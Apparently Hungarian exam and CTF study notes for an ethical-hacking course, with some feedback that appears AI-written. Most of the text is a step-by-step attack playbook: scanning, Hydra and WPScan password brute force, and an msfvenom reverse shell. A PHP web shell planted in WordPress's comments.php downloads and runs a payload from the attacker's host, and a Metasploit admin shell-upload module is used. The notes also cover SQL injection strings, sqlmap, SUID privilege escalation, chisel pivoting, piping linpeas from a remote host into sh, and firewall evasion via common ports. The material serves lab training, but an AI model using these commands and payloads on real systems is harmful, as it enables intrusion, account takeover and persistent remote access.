utolsó frissítés dátuma: 2026.11.03 16:00

Linkek:
- **Reverse Shell Generator (A legpraktikusabb eszköz):** [revshells.com](https://www.google.com/goto?url=CAESVwHrOzAVoYHVVw6ZI3yKAfUk_jnUXLeT4rU0qOgumsBic6R3AzRSIWLMkiepmXwWbnIhd1uXIj47lF23XlJnv7mSpIaHr9u_NSDGpvvwVTrVTbt87qCXwg) - Interaktív felület, ahol csak beírod az IP-det és a portodat, és azonnal legenerálja neked az összes létező nyelven (Bash, Python, PHP, Netcat, Ncatt, Msfvenom) a kész parancsokat.
- **Reverse shell gyűjtemény:** Internal All The Things - [Reverse Shell Cheat Sheet]([https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md](https://swisskyrepo.github.io/InternalAllTheThings/cheatsheets/shell-reverse-cheatsheet/)) - Kiváló gyűjtemény a TTY shell stabilizálási trükkökkel együtt.
- **Payload All The Things:** [GitHub - PayloadAllTheThings](https://www.google.com/goto?url=CAEScAHrOzAVJljJoZewvMC3YHCDm2-3QZMJ7vQQz-gCn5nJWMp92u2wOgIniLmGfl_D_AG-8hS5lj6QDif6tt07ugW3CtVFr5dtTMM6-fcfwIUImQg3NW8MUPKCASvCR_ZDr1mV8UNkbruml2JPoGMg4go) - A kiberbiztonsági szakma egyik legnagyobb "szentírása". Külön web shell, fordított shell és fájlfeltöltési (File Upload) megkerülési technikákkal.
- **Nmap Hivatalos Csalólap:** [Nmap Reference Guide](https://www.google.com/goto?url=CAESWwHrOzAVmosdFHlmcQyw5Lv3si5nlTFCWUeVHBw_uIhD99w3XSSTwmxdpIWHEOPQeKeyO_lSU1_mbjp26cTx9GYMIQZlg7tbLA1MTvQG316SO0ZqvpwJqNu52Ho) - Minden létező scan típus és időzítési flag pontos leírása.

---
# Nmap (Alapok és Ping letiltása)

Ha a célpont tűzfala blokkolja az ICMP (ping) kéréseket, az Nmap alapértelmezetten "halottnak" láthatja a gazdagépet. Ezt a `-Pn` kapcsolóval lehet megkerülni (kihagyja a host discovery fázist).

```shell
# Alapvető portpásztázás a megadott tartományon, ping nélkül
sudo nmap -Pn -p <RANGE> <TARGET_IP>

# Ping letiltása és gyors szkennelés
nmap -Pn <TARGET_IP>

# Saját gépen futó listenerek ellenőrzése (nyitott TCP portok és a hozzájuk tartozó folyamatok)
ss -tlpn
```

---

# Éles hackelés no. I (Felderítés és Brute-Force)

1. Nmap (Részletes felderítés)

```shell
# SYN stealth scan, verziódetekció a megadott portokon 
sudo nmap -sS -sV -p <RANGE> <TARGET_IP>
```

2. Könyvtár- és fájlkeresés (Dirb / Dirbuster / Gobuster)

```shell
# Alapértelmezett keresés a közös szójegyzékkel
dirb http://<TARGET_IP> /usr/share/wordlists/dirb/common.txt

# Kifejezetten az /admin/ alkönyvtár pásztázása
dirb http://<TARGET_IP>/admin/ /usr/share/wordlists/dirb/common.txt
```

3. Hydra (Hitelesítési adatok tesztelése HTTP-n keresztül)

```shell
# Példa HTTP Basic Authentication törésére az /admin könyvtárban:
hydra -l admin -P /usr/share/wordlists/rockyou.txt <TARGET_IP> http-get /admin/
```

4. Dirb (Hitelesített / Rekurzív keresés kiterjesztésekkel)

```shell
# Keresés egy adott könyvtárban
dirb http://<TARGET_IP>/admin/ /usr/share/wordlists/dirb/common.txt

# Hitelesített keresés (-u felhasználó:jelszó), PHP kiterjesztésre szűrve (-X), rekurzívan (-r)
dirb http://<TARGET_IP>/admin/ /usr/share/wordlists/dirb/common.txt -u admin:password123 -X .php -r
```

---

# Éles hackelés no. II (Reverse Shell és Kódvégrehajtás)

1. Msfvenom payload generálása

```shell
# Linux x64 Reverse TCP ELF bináris gyártása
msfvenom -p linux/x64/shell_reverse_tcp LHOST=<OWN_IP> LPORT=4444 -f elf > revshell.elf

# Elérhető payloadok listázása (Ellenőrzés)
msfvenom -l payloads
```

2. Helyi webszerver indítása a fájl kiszolgálásához

```shell
# Ahol a generált revshell.elf található, ott indítsd el
python3 -m http.server 8000
```

3. TERMINAL II. - Netcat listener indítása

```shell
# Kapcsolat fogadása a 4444-es porton (Javasolt a -n és -e/v helyett a -lvnp használata)
nc -lvp 4444
```

4. PHP web shell / végrehajtó script írása

_(Javítás: Fontos, hogy a python szervered a **8000-es porton fut**, így a PHP scriptben a `wget` parancsnál kötelező kitenni a portot, különben a célszerver a 80-as alapértelmezett porton keresné a fájlt! Továbbá érdemes a hátterezést `&` jelet kitenni a végére, nehogy a weboldal betöltése lefagyjon.)_

**Lépések**

```shell
cd /tmp
rm -f /tmp/<SHELL_NAME>
wget http://<OWN_IP>/<SHELL_NAME>
chmod 777 /tmp/<SHELL_NAME>
/tmp/<SHELL_NAME>
```

```php
<?php
// Letöltés a 8000-es portról, jogosultságadás, majd futtatás a háttérben
exec('cd /tmp; rm -f revshell.elf; wget http://<OWN_IP>:8000/revshell.elf; chmod +x revshell.elf; ./revshell.elf &', $output, $result_code);

echo "Returned with status $result_code and output:\n";
print_r($output);
?>
```

5. Végrehajtás

Töltsd fel a PHP fájlt a sebezhető felületre (vagy írd felül egy meglévő sablon fájlját), majd hívd meg a böngészőből (pl. `http://<TARGET_IP>/wp-content/themes/twentytwenty/comments.php`).

6. TERMINAL II. - TTY Shell stabilizálása

Amikor a Netcat elkapja a kapcsolatot, a shell korlátozott lesz. Stabilizáljuk Python segítségével:

```shell
python3 -c 'import pty;pty.spawn("/bin/bash")'
```

7. TERMINAL I. - Metasploit payloadok keresése

```shell
# Lépj be a konzolba 
msfconsole 
# A konzolon belül listázd a payloadokat vagy keress rájuk 
msf6 > show payloads 
msf6 > search type:payload platform:linux
```

---

# Wordpress hackelés

## I. Megközelítés: Manuális és WPScan alapú tesztelés

0. Felderítés és Portpásztázás

A célpont elérhetőségének ellenőrzése és a nyitott portok, futó szolgáltatások verzióinak felderítése.

```shell
# Elérhetőség ellenőrzése
ping -c 4 <TARGET_IP>

# TCP SYN és Verzió detekciós pásztázás (Root/Sudo jog szükséges a SYN-hez)
nmap -sS -sV <TARGET_IP>
```

1. WordPress specifikus sebezhetőség- és felhasználó-felderítés

A `wpscan` segítségével azonosíthatók a sebezhető bővítmények (`ap`), témák (`at`) és a regisztrált felhasználók (`u`).

```shell
sudo wpscan --url http://<TARGET_IP> -e at,ap,u
```

_Sikeres lefutás esetén a kimenet megmutatja a létező felhasználóneveket (pl. `admin`)._

2. Jelszó-brute-force támadás (Szótár alapú)

Ha megvan a felhasználónév, a `rockyou.txt` szójegyzék segítségével megkísérelhető a jelszó kitalálása.  
_(Javítás: a gyári Kali Linux útvonal `/usr/share/...` és nem `/user/share/...`)_

```shell
sudo wpscan --url http://<TARGET_IP> -U admin -P /user/share/wordlists/rockyou.txt
```

3. Adminisztrációs felület és Perzisztencia (Web Shell)

Sikeres bejelentkezés után a `http://<TARGET_IP>/wp-admin` felületen a sablonszerkesztő segítségével egy meglévő PHP fájl (pl. `comments.php`) módosításával kód-végrehajtás érhető el.

4. Kártevő (Payload) generálás és Reverse Shell indítás

I. **Payload elkészítése:** Generáljunk egy Linux x64-es reverse shell binárist `msfvenom`-mal. _(Javítás: A kimeneti fájl neve egyezzen meg a PHP-ban hivatkozott névvel!)_

```shell
msfvenom -p linux/x64/shell_reverse_tcp LHOST=<OWN_IP> LPORT=4444 -f elf > revshell.elf
```

 II. **Kiszolgáló indítása:** Indítsunk egy ideiglenes HTTP szervert a saját gépünkön azon a porton, ahonnan a célszámítógép le fogja tölteni a binárist. _(A PHP kód alapértelmezett HTTP portot (80) feltételez, így vagy a python szervert kell 80-as porton indítani sudo-val, vagy a PHP-ban átírni a portot 8000-re!)_

```shell
# Ha a PHP-ban http://<SAJÁT_IP>:8000/revshell.elf szerepel: 
python3 -m http.server 8000
```

III. **Netcat figyelő (Listener) indítása:** Egy másik terminálban indítsunk egy figyelőt a reverse shell fogadására:

```shell
nc -lvnp 4444
```

IV. **PHP kód beillesztése és végrehajtása:** Illesszük be a módosított kódot a WordPress 
`comments.php`-ba, majd látogassunk el az oldalra, ami meghívja ezt a PHP fájlt.

```shell
<?php
// Letölti, futtathatóvá teszi és háttérben elindítja a reverse shellt
exec('cd /tmp && rm -f revshell.elf && wget http://<SAJÁT_IP>:8000/revshell.elf && chmod +777 revshell.elf && ./revshell.elf &');
?>
```

V. 5. **TTY Shell stabilizálás:** Amint a Netcat kapcsolat létrejött, a korlátozott shellből egy teljes értékű Bash shellt nyithatunk:

```shell
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

---

## II. Megközelítés: Metasploit Framework (msfconsole)

A manuális módszer helyett a Metasploit beépített moduljaival automatizálható a folyamat, ha ismert sebezhetőség vagy érvényes hitelesítési adat áll rendelkezésre.

```Shell
# Msfconsole indítása
msfconsole 
```

Keresés és modul kiválasztása

```shell
msf6 > search wordpress shell
```

Ez kilistázza a különböző WordPress exploitokat (pl. `exploit/unix/webapp/wp_admin_shell_upload`, ami érvényes admin jelszó birtokában automatikusan feltölt egy backdoor-t).

```shell
msf6 > use exploit/unix/webapp/wp_admin_shell_upload
```

Opciók beállítása és ellenőrzése

```shell
msf6 exploit(...) > show options
msf6 exploit(...) > set RHOSTS <TARGET_IP>
msf6 exploit(...) > set USERNAME admin
msf6 exploit(...) > set PASSWORD <KITALÁLT_JELSZÓ>
msf6 exploit(...) > set LHOST <OWN_IP>
```

Payloadok listázása és végrehajtás

A `show payloads` paranccsal megnézhetjük az adott modulhoz használható payloadokat (pl. generic reverse shell vagy Meterpreter).

```shell
msf6 exploit(...) > show payloads
msf6 exploit(...) > set PAYLOAD linux/x64/meterpreter/reverse_tcp
msf6 exploit(...) > exploit
```

Sikeres futás esetén egy interaktív **Meterpreter** sessiont kapunk, ami sokkal több beépített funkcióval rendelkezik, mint egy sima Netcat (`nc`) kapcsolat.

---
A beküldött jegyzeteid és a kódjaid logikája teljesen jó kiindulási alapot adnak, látszik, hogy érted a folyamat egymásra épülését (felderítés → hozzáférés → stabilizálás). Azonban kódminőségi és gyakorlati szempontból van néhány kritikus pont, amelyeken a ZH-n pontokat veszíthetsz, vagy a laborban elakadhatsz.

Az alábbiakban elemzem a kódodat, majd összegyűjtöm a ZH-ra legfontosabb etikus hackelési technikákat és elméleti alapokat.

---

# További etikus hackelési technikák a ZH-ra

A WordPress-specifikus módszereken túl a kiberbiztonsági vizsgákon (mint a Certified Ethical Hacker vagy az egyetemi laborok) az alábbi témakörök fordulnak elő a leggyakrabban:

1. TTY Shell teljes körű stabilizálása (Hogy működjön az iránygomb és a TAB)

A `python3 -c 'import pty; pty.spawn("/bin/bash")'` parancs után a shell még mindig instabil: ha megnyomod a `CTRL+C`-t, kilép a Netcat, és nem működik a nyílbillentyű sem. A laborban a következő lépéssorozatot várják el:

1. Miután megvan a python pty shell, nyomj **`CTRL+Z`**-t (ez háttérbe teszi a netcat-et).
2. A saját (kali) terminálodba írd be: **`stty raw -echo; fg`** majd nyomj Entert (ez átadja a billentyűzet-kezelést).
3. Írd be: **`reset`** és nyomj Entert.
4. Végül add ki ezeket a környezeti változókat:

```shell
export SHELL=bash
export TERM=xterm-256color
```

_Ezután már működni fognak a nyilak, a TAB kiegészítés és a szövegszerkesztők (nano/vi) a célszámítógépen._

2. Lokális jogosultságemelés (Privilege Escalation) felderítése

Miután a webes sebezhetőségen (pl. WordPress) keresztül bejutottál mint alacsony jogú felhasználó (`www-data`), a cél a `root` jog megszerzése. Erre a ZH-n ezeket fogják kérdezni:

- **SUDO jogok ellenőrzése:** `sudo -l` (Megnézni, hogy a jelenlegi felhasználó futtathat-e bármit rootként jelszó nélkül).
- **SUID bites fájlok keresése:** Olyan programok, amik a tulajdonos (root) jogaival futnak.
```shell
find / -perm -4000 -type f 2>/dev/null
```

- **GTFOBins használata:** Ha találsz egy olyan SUID programot vagy sudo jogot, mint a `find`, `less`, `awk` vagy `nano`, keresd ki a [GTFOBins](https://www.google.com/goto?url=CAESWAHrOzAVOIwwFG0mNtJB_iN_1SgYFH9-UweW48xM9VFRQXGNVE3exZf3B4qu9FHcgYaMo1jwE5NIUTieB7D1kwwgZLZVg8Aqsl9O3IHjpnnnuuInVW_CUl4) oldalon a megfelelő parancsot, amivel azonnal root shellt kapsz.

3. SQL Injekció (SQLi) manuálisan és automatizáltan

Ha a felderítés során bejelentkezési űrlapot vagy keresőt találsz, az SQLi az elsődleges célpont.

- **Manuális teszt:** `' OR 1=1 -- -` vagy `' UNION SELECT NULL, NULL -- -` (oszlopok számának kiderítése).
- **Automatizált (Sqlmap):** Ha találsz egy sebezhető URL-t (pl. `http://target/page.php?id=1`):

```shell
sqlmap -u "http://target/page.php?id=1" --dbs --batch
```

4. Kereszthivatkozások és Hasznos Linkek a felkészüléshez

- **GTFOBins:** [gtfobins.github.io](https://www.google.com/goto?url=CAESWAHrOzAVOIwwFG0mNtJB_iN_1SgYFH9-UweW48xM9VFRQXGNVE3exZf3B4qu9FHcgYaMo1jwE5NIUTieB7D1kwwgZLZVg8Aqsl9O3IHjpnnnuuInVW_CUl4) – Nélkülözhetetlen a Linux jogosultságemeléshez (Privilege Escalation).
- **PayloadAllTheThings (SQLInjekció):** [GitHub Link](https://www.google.com/goto?url=CAESjAEB6zswFYtk4gGa6TlyiJNDenpri7rv9MDgxInUm9nPb71B-tP1exScgfumLMxlDyPqF4mw3Mhr-z7EqMEw0e9mOeC-k3frSeLUBI-M6kt-v1hjbP4QgXXO54SYac5EXl12eoKSQTmUiS5bk9j7YtpEclq50lC0u301OoRlcHlPpulUUMdw29nvuSTPdQ) – Ha a vizsgán manuálisan kell kicsikarni egy adatbázist.

---

1. Többgépes CTF Stratégia & Időmenedzsment

- **Párhuzamosítás:** Ne várd meg, amíg az Nmap végez az első géppel. Indítsd el a pásztázást a teljes hálózati tartományra a háttérben, és mentsd el a kimenetet fájlba (`-oA` flag).
- **Metodika:** Kövesd szigorúan az **Információgyűjtés ➔ Sebezhetőség-keresés ➔ Exploiterelés ➔ Jogosultságemelés ➔ Pivotálás** láncolatot.

---

2. Kulcsfontosságú CTF Technikák és Parancsok

A. Hálózati felderítés (Gyors és hatékony)

Ahelyett, hogy gépenként egyesével haladnál, az első 5 percben térképezd fel a teljes hálózatot:

```shell
# Élő gépek gyors keresése pingeléssel a tartományon (pl. 10.10.10.0/24)
nmap -sn 10.10.10.0/24 -oG ping_scan.txt

# Az összes gép összes portjának gyors átnézése (szolgáltatás-verziók nélkül, csak nyitott portok)
sudo nmap --min-rate 5000 -p- 10.10.10.0/24 -oA full_network_ports
```

B. Webes felderítés (Sok gép esetén)

Ha több gépen is fut webszerver, a manuális nézegetés helyett használj automatizált screenshot-készítőt vagy gyors könyvtárkeresőt:

```shell
# Gobuster - sokkal gyorsabb, mint a dirb (ZH-n időt nyersz vele)
# Telepítés ha nincs: sudo apt install gobuster
gobuster dir -u http://<TARGET_IP> -w /usr/share/wordlists/dirb/common.txt -x php,txt,html -t 50
```

C. Pivotálás (Pivoting) – Amikor a belső hálózatba kell ugrani

Többgépes CTF-eknél szinte biztos, hogy az első gép feltörése után találsz egy második hálózati kártyát (pl. `eth1` vagy `ens38`), ami egy belső, rejtett hálózatra csatlakozik, amit a Kali gépedről közvetlenül nem érsz el.

- **Chisel használata (A legstabilabb port-forward eszköz):**

 1. _Saját gépeden (Kali):_ Indítsd el a Chisel szervert:
 
```shell
chisel server -p 8002 --reverse
```

2. _A feltört (áldozat) gépen:_ Juttasd fel a chisel binárist, és csatlakozz vissza:

```shell
./chisel client <KALI_IP>:8002 R:socks
```

3. _Kali gépen:_ A `/etc/proxychains4.conf` fájl aljára írd be: `socks5 127.0.0.1 1080`.
4. Ezután bármilyen parancsot futtathatsz a belső hálózati gépek ellen a `proxychains` előtaggal (pl. `proxychains nmap -Pn -sT -p 80 192.168.56.10`).

D. Gyors Linux Privilege Escalation (Ha megvan az alacsony jogú shell)

CTF-eken az idő szűke miatt nem éri meg mindent manuálisan keresni. Használd a **LinPEAS** scriptet.

1. Saját gépeden indíts egy Python webszervert ott, ahol a `linpeas.sh` van.
2. A feltört gépen futtasd memóriából (így nem hagy nyomot a lemezen, és gyorsabb):
   
```shell
curl -s http://<KALI_IP>:8000/linpeas.sh | sh
```

3. **Mit nézz a kimenetben?** A **PIROS/SÁRGA** kiemelések 95%-ban azonnali root jogot jelentenek (pl. sebezhető kernel verzió, jelszavak konfigurációs fájlokban, vagy veszélyes SUID bitek).

---

## Tipikus CTF / ZH Csapdák (Rabbit Holes)

- **A "Látszat-sebezhetőség":** Találsz egy régi verziójú szolgáltatást, amire van exploit, de nem fut le. _Megoldás:_ Ellenőrizd a pontos architektúrát (`uname -m` vagy `file bináris`). Az x86 exploit nem fog futni x64-en, vagy fordítva.
- **Tűzfalak és kimenő kapcsolatok:** A reverse shell elindul a célponton, de nem érkezik meg a Netcatodra. _Megoldás:_ A célszerver tűzfala blokkolhatja a szokatlan kimenő portokat (mint a 4444). Indítsd a Netcat listenert a **80-as, 443-as vagy 53-as** porton – ezeket a tűzfalak általában kiengedik.

---

# A Metasploit előnyei több gépnél

Ha a ZH engedi a Metasploit használatát, több gép esetén a **Workspace** funkció életmentő.

```shell
msf6 > workspace -a ZH_Feladatok    # Új munkaterület létrehozása
msf6 > db_nmap -sS -sV 10.10.10.0/24 # Elmenti az nmap eredményeket az MSF adatbázisba
msf6 > hosts                        # Kilistázza az összes talált gépet
msf6 > services                     # Kilistázza az összes talált nyitott szolgáltatást port szerint
```
